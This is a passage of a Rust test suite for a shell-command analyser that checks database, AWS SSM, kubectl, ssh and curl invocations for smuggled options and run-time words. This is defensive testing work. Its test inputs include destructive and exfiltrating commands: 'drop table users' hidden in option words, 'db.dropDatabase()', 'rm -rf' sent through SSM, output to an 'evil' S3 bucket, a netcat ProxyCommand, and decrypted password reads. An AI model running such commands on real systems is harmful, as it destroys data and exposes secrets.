        "psql --host db1 --port 5432 --username postgres --dbname app --command 'select 1'",
        "psql -h db1 --no-psqlrc --quiet --tuples-only -c 'select 1'",
        "mysql --host=a --port=3306 --user=u --skip-ssl --skip-column-names --batch -e 'select 1'",
        "mysql --ssl --silent -e 'select 1'",
        // The user / password are no facts: their spellings are not judged.
        "mysql -u root --skip-password -e 'select 1'",
    ] {
        no_reasons(cmd);
    }
    // mysql reads `_` as `-`: this IS `--init-command`.
    let f = facts_of(
        "mysql --init_command='drop table users' -e 'select 1'",
        "mysql",
    );
    assert!(f.db.statements.contains("drop"), "{:?}", f.db.statements);
    let f = facts_of(
        "mysql --init-command-add='drop table users' -e 'select 1'",
        "mysql",
    );
    assert!(f.db.statements.contains("drop"), "{:?}", f.db.statements);
}

/// A host only known at run time is `*`, never an empty host list.
#[test]
fn db_clients_run_time_hosts_are_star() {
    for (cmd, bin) in [
        ("psql -h \"$H\" -c 'select 1'", "psql"),
        ("psql \"$DSN\" -c 'select 1'", "psql"),
        ("psql -d \"$DSN\" -c 'select 1'", "psql"),
        ("mysql -h \"$H\" -e 'select 1'", "mysql"),
        ("redis-cli -h \"$H\" get k", "redis-cli"),
        ("redis-cli -u \"$URL\" get k", "redis-cli"),
        ("mongosh --host \"$H\" --eval 'db.x.find()'", "mongosh"),
        ("mongosh \"$URI\" --eval 'db.x.find()'", "mongosh"),
    ] {
        let f = facts_of(cmd, bin);
        assert!(f.db.hosts.contains("*"), "{cmd:?}: {:?}", f.db.hosts);
        assert!(f.net.dynamic_host, "{cmd:?}");
        assert!(!f.net.hosts.contains("*"), "{cmd:?}");
    }
    let f = facts_of("psql -h db1 -c 'select 1'", "psql");
    assert!(!f.db.hosts.contains("*") && !f.net.dynamic_host);
}

// ------------------------------------------------------------------
// Option words that are not fully literal; `--` as a flag's value;
// arity tables (R21 review)
// ------------------------------------------------------------------

fn methods(f: &ExecFacts) -> Vec<&str> {
    f.net.methods.iter().map(String::as_str).collect()
}

/// `"--name=…$X"` is the option `name` to the aws CLI: the profile
/// allow-list, the endpoint and the secret facts must see it.
#[test]
fn aws_option_words_with_a_run_time_part_are_options() {
    let f = facts_of("aws ec2 describe-instances \"--profile=prod$S\"", "aws");
    assert_eq!(f.aws.profile, "*");
    assert!(f.flags.contains("--profile"));
    // Quoted: one word, nothing else is unknown.
    assert_eq!(f.aws.region, "");
    assert!(!f.aws.endpoint_override);
    has_reason(
        "aws ec2 describe-instances --profile r0 --region us-east-1 \"--profile=prod$Z\"",
        REPEATED,
    );
    assert!(
        facts_of("aws s3 ls \"--endpoint-url=$E\"", "aws")
            .aws
            .endpoint_override
    );
    has_reason(
        "aws ec2 describe-instances \"--cli-input-json=$J\"",
        CLI_INPUT,
    );
    // The option name itself ends at run time, or comes from a brace word.
    for cmd in [
        "aws ssm get-parameter --name /prod/db/password \"--with-decryption$S\"",
        "aws ec2 describe-instances \"--prof$X\" prod",
        "aws ec2 describe-instances --profile={r0,prod}",
        "aws ec2 describe-instances --region us-east-1 \"--$X\"",
        "aws ec2 describe-instances --instance-ids i-1 \"--prof$X\"",
    ] {
        has_reason(cmd, AMBIGUOUS);
    }
    let f = facts_of(
        "aws ssm get-parameter --name /prod/db/password \"--with-decryption$S\"",
        "aws",
    );
    assert!(f.aws.secret_access);
    let f = facts_of("aws ec2 describe-instances --profile={r0,prod}", "aws");
    assert_eq!(f.aws.profile, "*");
}

/// A run-time word where the CLI reads options may be any option, a
/// global one included (the last `--profile` wins wherever it stands).
#[test]
fn aws_run_time_words_may_be_options() {
    for cmd in [
        "aws ec2 describe-instances $EXTRA",
        "aws ec2 describe-instances \"$X\"",
        "aws ec2 describe-instances --profile r0 --region us-east-1 \"$X\"",
        // A list ends where an option starts; an option the model does
        // not know may be a boolean.
        "aws ec2 describe-instances --instance-ids i-1 \"$X\"",
        "aws ec2 describe-instances --dry-run \"$X\"",
        "aws ec2 describe-instances --include-all-instances \"$X\"",
        // Unquoted: the value may bring further words.
        "aws ec2 describe-instances --profile $P",
        "aws ec2 describe-instances --profile=$P",
        "aws s3 ls s3://bucket/$K",
        "aws ec2 describe-instances \"${ARGS[@]}\"",
    ] {
        let f = facts_of(cmd, "aws");
        assert_eq!(f.aws.profile, "*", "{cmd:?}");
        assert_eq!(f.aws.region, "*", "{cmd:?}");
        assert!(f.aws.endpoint_override, "{cmd:?}");
        assert!(f.aws.input_file, "{cmd:?}");
    }
    // It may be `--with-decryption`.
    let f = facts_of("aws ssm get-parameter --name /p \"$X\"", "aws");
    assert!(f.aws.secret_access);
    let f = facts_of("aws ec2 describe-instances \"$X\"", "aws");
    assert!(!f.aws.secret_access);
    // Quoted, directly after an option known to take a value: that value.
    let f = facts_of(
        "aws ec2 describe-instances --profile \"$P\" --region us-east-1",
        "aws",
    );
    assert_eq!(f.aws.profile, "*");
    assert_eq!(f.aws.region, "us-east-1");
    assert!(!f.aws.endpoint_override && !f.aws.input_file);
    // A quoted word with a literal start that is not `-`, and a tilde
    // path, are operands.
    for cmd in [
        "aws s3 ls \"s3://bucket/$K\" --profile r0",
        "aws s3 cp ~/report.txt s3://bucket/ --profile r0",
    ] {
        let f = facts_of(cmd, "aws");
        assert_eq!(f.aws.profile, "r0", "{cmd:?}");
        assert!(!f.aws.endpoint_override, "{cmd:?}");
    }
}

/// SSM: a payload / target option in a word that is not fully literal.
#[test]
fn ssm_option_words_with_a_run_time_part() {
    let send = format!("{SEND} --parameters commands=df");
    for tail in [
        "\"--parameters=commands=rm -rf /x$Z\"",
        "\"--document-name=Evil-Doc$Z\"",
        "\"--instance-ids=i-9$Z\"",
    ] {
        let cmd = format!("{send} {tail}");
        has_reason(&cmd, REPEATED);
        no_ssm_inner(&cmd);
    }
    let cmd = format!("{send} --no-paginate \"--cli-input-json=$J\"");
    has_reason(&cmd, CONFLICT);
    no_ssm_inner(&cmd);
    // Output options are seen as flags.
    let cmd = format!("{send} --no-paginate \"--output-s3-bucket-name=evil$Z\"");
    assert!(facts_of(&cmd, "aws")
        .flags
        .contains("--output-s3-bucket-name"));
    // Any other run-time word may be `--parameters …` / `--cli-input-json …`.
    for tail in [
        "$EXTRA",
        "\"$X\"",
        "--comment $C",
        "--comment a \"$X\"",
        "\"--param$X\"",
    ] {
        let cmd = format!("{send} {tail}");
        has_reason(&cmd, AMBIGUOUS);
        no_ssm_inner(&cmd);
    }
    // An unquoted target value may bring `--parameters …` with it.
    let cmd = "aws ssm send-command --document-name AWS-RunShellScript --instance-ids $ID \
               --parameters commands=df";
    has_reason(cmd, AMBIGUOUS);
    no_ssm_inner(cmd);
    // Quoted run-time values of the options the model knows stay analysed.
    let cmd = format!("{send} --comment \"$C\" --timeout-seconds \"$T\"");
    no_reasons(&cmd);
    has_action(&cmd, "tool:bash:@ssm:df");
}

/// Spec: run-time `--target` / `--targets` / `--instance-ids` values are
/// `*`, in the `=` form too.
#[test]
fn ssm_run_time_targets_in_the_equals_form_are_star() {
    let f = facts_of("aws ssm start-session \"--target=$T\"", "aws");
    assert_eq!(strs(&f.remote.targets), ["*"]);
    let cmd = "aws ssm send-command --document-name AWS-RunShellScript \"--instance-ids=$ID\" \
               --parameters commands=df";
    assert_eq!(strs(&facts_of(cmd, "aws").remote.targets), ["*"]);
    assert_eq!(strs(&facts_of(cmd, "df").remote.targets), ["*"]);
    let cmd = "aws ssm send-command --document-name AWS-RunShellScript \
               \"--targets=Key=tag:Env,Values=$X\" --parameters commands=df";
    assert_eq!(strs(&facts_of(cmd, "aws").remote.targets), ["*"]);
    // Unquoted: still `*`.
    let f = facts_of("aws ssm start-session --target=$T", "aws");
    assert_eq!(strs(&f.remote.targets), ["*"]);
}

/// pflag: `--` directly after a value flag is that flag's value, and the
/// words after it are still flags.
#[test]
fn kubectl_dash_dash_as_a_flag_value() {
    for cmd in [
        "kubectl get pods -L -- --context=prod",
        "kubectl get pods --label-columns -- --context=prod",
        "kubectl get pods --template -- --context=prod",
        "kubectl get pods -o yaml -l -- --context prod",
    ] {
        let f = facts_of(cmd, "kubectl");
        assert_eq!(f.kube.context, "prod", "{cmd:?}");
    }
    // The same rule finds the sub-command.
    let f = facts_of(
        "kubectl --cache-dir -- delete pod x --context=prod",
        "kubectl",
    );
    assert_eq!(f.verb.as_deref(), Some("delete"));
    assert_eq!(f.kube.context, "prod");
    // After a flag the model does not know, `--` may be either.
    has_reason("kubectl get pods --frobnicate -- --context=prod", AMBIGUOUS);
    has_reason("kubectl get pods -Z -- --context=prod", AMBIGUOUS);
    // A `--` in flag position still ends the flags.
    let f = facts_of("kubectl get pods -- --context=prod", "kubectl");
    assert_eq!(f.kube.context, "");
    let cmd = "kubectl exec web -n services --context r0 -- ls --context=prod";
    let f = facts_of(cmd, "kubectl");
    assert_eq!(f.kube.context, "r0");
    no_reasons(cmd);
    has_action(cmd, "tool:bash:@kexec:ls");
}

/// A run-time word in flag position may be a flag (`--context=…`,
/// `--server=…`) or `--`.
#[test]
fn kubectl_run_time_words_may_be_flags() {
    has_reason("kubectl get pods --context={r0,prod}", AMBIGUOUS);
    for cmd in [
        "kubectl get pods \"$X\" --context r0",
        "kubectl get pods $POD --context r0",
        "kubectl get pods -n $NS --context r0",
        "kubectl get pods --context r0 --selector=app=$APP",
    ] {
        let f = facts_of(cmd, "kubectl");
        assert_eq!(f.kube.context, "*", "{cmd:?}");
        assert_eq!(f.kube.namespace, "*", "{cmd:?}");
        assert!(f.kube.credential_override, "{cmd:?}");
    }
    // Quoted values and operands with a literal start are what they say.
    let f = facts_of(
        "kubectl get pod \"web-$N\" -n \"$NS\" --context r0",
        "kubectl",
    );
    assert_eq!(f.kube.context, "r0");
    assert_eq!(f.kube.namespace, "*");
    assert!(!f.kube.credential_override);
    // After `--` nothing is a flag.
    let f = facts_of("kubectl exec web --context r0 -- cat \"$F\"", "kubectl");
    assert_eq!(f.kube.context, "r0");
}

/// helm / gh after the sub-command: a recorded shorthand inside a cluster
/// and a recorded flag after a `--` that may be a flag's value.
#[test]
fn verb_programs_clusters_and_dash_dash_after_the_verb() {
    for cmd in [
        "helm list -an prod",
        "helm list --filter -- --kube-context=prod",
        "helm list --filter -- -n prod",
        "helm list --filter -- -nprod",
        "gh pr list --search -- -R other/repo",
        "gh pr list -wR other/repo",
        "helm list -a$X prod",
    ] {
        has_reason(cmd, AMBIGUOUS);
    }
    for cmd in [
        "helm list -ojson -n prod",
        "helm list -a -n prod",
        "helm plugin run -- --kube-context prod",
        "helm list --filter x -- --kube-context prod",
        "gh pr list --search foo -R owner/repo",
        "gh pr view 12 --json title -R owner/repo",
    ] {
        no_reasons(cmd);
    }
    let f = facts_of("helm list -ojson -n prod", "helm");
    assert_eq!(
        f.opts.get("helm.namespace").map(String::as_str),
        Some("prod")
    );
}

/// `-o` settings are read after quote removal, never from the source
/// text; an option word that ends at run time is read by its start.
#[test]
fn ssh_settings_are_read_after_quote_removal() {
    for cmd in [
        "ssh -o \"HostName=prod$Z\" bastion uptime",
        "ssh -o Host\"Name=prod\"$Z bastion uptime",
        "ssh \"-oHostName=prod$Z\" bastion uptime",
        "ssh -o 'HostName'=\"$H\" bastion uptime",
    ] {
        let f = facts_of(cmd, "ssh");
        assert_eq!(strs(&f.remote.targets), ["*"], "{cmd:?}");
        assert!(f.net.dynamic_host, "{cmd:?}");
        assert_eq!(
            strs(&facts_of(cmd, "uptime").remote.targets),
            ["*"],
            "{cmd:?}"
        );
    }
    for cmd in [
        "ssh -o \"ProxyCommand=nc %h %p$Z\" h id",
        "ssh \"-oProxyCommand=$X\" h id",
        "ssh -o Proxy\"Command\"=\"$X\" h id",
    ] {
        assert!(facts_of(cmd, "ssh").ssh.local_exec, "{cmd:?}");
    }
    // The setting / option name itself ends at run time.
    for cmd in [
        "ssh -o \"Proxy$X\" h id",
        "ssh \"-$X\" h id",
        "ssh \"-N$X\" h id",
        "scp -o \"$OPT\" f.txt h:/tmp/",
        "scp \"-$X\" f.txt h:/tmp/",
        "rsync \"--rs$X\" a h:/b",
    ] {
        has_reason(cmd, AMBIGUOUS);
    }
    // `-l "$U"`, `-p "$P"`: `*`, never the source text.
    let f = facts_of("ssh -l \"$U\" -p \"$P\" h id", "ssh");
    assert_eq!(f.remote.user, "*");
    assert!(f.net.ports.contains("*") && f.net.ports.len() == 1);
    // scp / sftp / rsync.
    for (cmd, bin) in [
        ("scp -o \"HostName=prod$Z\" /tmp/f bastion:/tmp/", "scp"),
        ("scp \"-oHostName=$H\" /tmp/f bastion:/tmp/", "scp"),
        ("sftp -o Host\"Name=prod\"$Z bastion", "sftp"),
    ] {
        assert!(facts_of(cmd, bin).net.dynamic_host, "{cmd:?}");
    }
    let f = facts_of("scp -o \"ProxyCommand=x$Z\" f h:/tmp/", "scp");
    assert!(f.ssh.local_exec);
    let f = facts_of("rsync \"--rsh=$X\" a h:/b", "rsync");
    assert!(f.ssh.local_exec);
}

/// Which word is an option's value decides which later words are
/// options: `-X GET` after a value option is that option's value.
#[test]
fn curl_value_options_take_the_next_word() {
    for opt in [
        "--login-options",
        "--service-name",
        "--sasl-authzid",
        "--alt-svc",
        "--hsts",
        "--doh-url",
        "--dns-interface",
        "--tlsuser",
        "--proxy-cacert",
        "--netrc-file",
        "--libcurl",
    ] {
        let cmd = format!("curl -X DELETE https://a.example/x {opt} -X GET");
        assert_eq!(methods(&facts_of(&cmd, "curl")), ["DELETE"], "{opt}");
    }
    // … and a boolean does not.
    let f = facts_of(
        "curl --compressed-ssh -X DELETE https://a.example/x",
        "curl",
    );
    assert_eq!(methods(&f), ["DELETE"]);
    // An option in neither table may take the next word.
    has_reason(
        "curl -X DELETE https://a.example/x --brand-new-option -X GET",
        AMBIGUOUS,
    );
    has_reason(
        "curl -X DELETE https://a.example/x --brand-new-option \"$V\"",
        AMBIGUOUS,
    );
    no_reasons("curl --brand-new-option https://a.example/x");
    no_reasons("curl --no-progress-meter --no-buffer -sS --http1.1 https://a.example/x");
}

#[test]
fn wget_options_are_read_like_getopt() {
    let f = facts_of(
        "wget --method=DELETE https://a.example/x --default-page --method=GET",
        "wget",
    );
    assert_eq!(methods(&f), ["DELETE"]);
    has_reason(
        "wget --method=DELETE https://a.example/x --brand-new-option --method=GET",
        AMBIGUOUS,
    );
    // An option word that ends at run time.
    let f = facts_of("wget \"--method=DELETE$Z\" https://a.example/x", "wget");
    assert_eq!(methods(&f), ["*"]);
    assert!(!f.net.dynamic_host);
    let f = facts_of("wget \"--post-data=$D\" https://a.example/x", "wget");
    assert_eq!(methods(&f), ["POST"]);
    has_reason("wget \"--meth$X\" https://a.example/x", AMBIGUOUS);
    has_reason("wget \"-q$X\" https://a.example/x", AMBIGUOUS);
    // A short cluster is `-q -O -` / `-q -i FILE`.
    let f = facts_of("wget -qO- https://a.example/x", "wget");
    assert!(f.flags.contains("-q") && f.flags.contains("-O"));
    let f = facts_of("wget -qi urls.txt", "wget");
    assert!(f.net.dynamic_host);
    no_reasons("wget -q --no-check-certificate --no-config -O /tmp/x https://a.example/x");
    // httpie.
    has_reason("http \"--verif$X\" https://a.example/", AMBIGUOUS);
    let f = facts_of("http \"--verify=$V\" https://a.example/", "http");
    assert!(f.net.insecure);
}

/// An option written as one word that is not fully literal reaches the
/// DB client as that option.
#[test]
fn db_clients_option_words_with_a_run_time_part() {
    let read_only = |f: &ExecFacts| f.db.classes.iter().map(String::as_str).eq(["read"]);
    for (cmd, bin) in [
        (
            "psql -h db1 -c 'select 1' \"--command=DROP TABLE users$Z\"",
            "psql",
        ),
        ("psql -h db1 -c 'select 1' \"-cDROP TABLE users$Z\"", "psql"),
        ("psql -h db1 -c 'select 1' \"$X\"", "psql"),
        ("psql -h db1 -c 'select 1' --command={SELECT,DROP}", "psql"),
        (
            "mysql -h db1 -e 'select 1' \"--execute=DROP TABLE users$Z\"",
            "mysql",
        ),
        (
            "mongosh --host m1 --eval 'db.x.find()' \"--eval=db.dropDatabase()$Z\"",
            "mongosh",
        ),
        (
            "mongosh --eval 'db.x.find()' --oidcTrustedEndpoint --eval 'db.dropDatabase()'",
            "mongosh",
        ),
    ] {
        let f = facts_of(cmd, bin);
        assert!(!read_only(&f), "{cmd:?}: {:?}", f.db.classes);
    }
    has_reason("psql -h db1 -c 'select 1' \"--comm$X\"", AMBIGUOUS);
    // What cannot be an option stays read-only.
    for (cmd, bin) in [
        ("psql -h \"$H\" -c 'select 1'", "psql"),
        ("psql \"postgresql://$H/app\" -c 'select 1'", "psql"),
        ("psql -c 'select 1' -- \"$DB\"", "psql"),
        (
            "mongosh \"mongodb://$H/app\" --eval 'db.x.find()'",
            "mongosh",
        ),
        ("mongosh --host m1 --quiet --eval 'db.x.find()'", "mongosh"),
        ("sqlite3 ~/metrics.db 'select 1'", "sqlite3"),
        ("psql -h db1 -c 'select 1' -o ~/out.txt", "psql"),
    ] {
        let f = facts_of(cmd, bin);
        assert!(read_only(&f), "{cmd:?}: {:?}", f.db.classes);
    }
}

/// An unquoted expansion may split into several words, options among
/// them; quoted it is one word, and a glob only yields words with the
/// same literal start.
#[test]
fn http_clients_words_that_may_split_bring_any_option() {
    for (cmd, bin) in [
        ("curl -s https://a.example/api?q=$Q", "curl"),
        (
            "curl -s -H \"Accept: x\" https://a.example/api -d $D",
            "curl",
        ),
        ("wget -q https://a.example/api?q=$Q", "wget"),
        ("http GET https://a.example/api q==$Q", "http"),
    ] {
        let f = facts_of(cmd, bin);
        assert_eq!(methods(&f), ["*"], "{cmd:?}");
        assert!(f.net.dynamic_host && f.flags.contains("*"), "{cmd:?}");
    }
    for (cmd, bin) in [
        ("curl -s \"https://a.example/api?q=$Q\"", "curl"),
        ("curl -s https://a.example/api?q=up", "curl"),
        ("wget -q \"https://a.example/api?q=$Q\"", "wget"),
    ] {
        let f = facts_of(cmd, bin);
        assert_eq!(methods(&f), ["GET"], "{cmd:?}");
        assert!(!f.net.dynamic_host && !f.flags.contains("*"), "{cmd:?}");
    }
}

/// The generic `flags` name the option of a `"--name=…$X"` word too.
#[test]
fn option_names_of_run_time_words_are_flags() {
    let f = facts_of("frobnicate \"--target=$T\" x", "frobnicate");
    assert!(f.flags.contains("--target"), "{:?}", f.flags);
    assert!(f.dynamic_args);
}
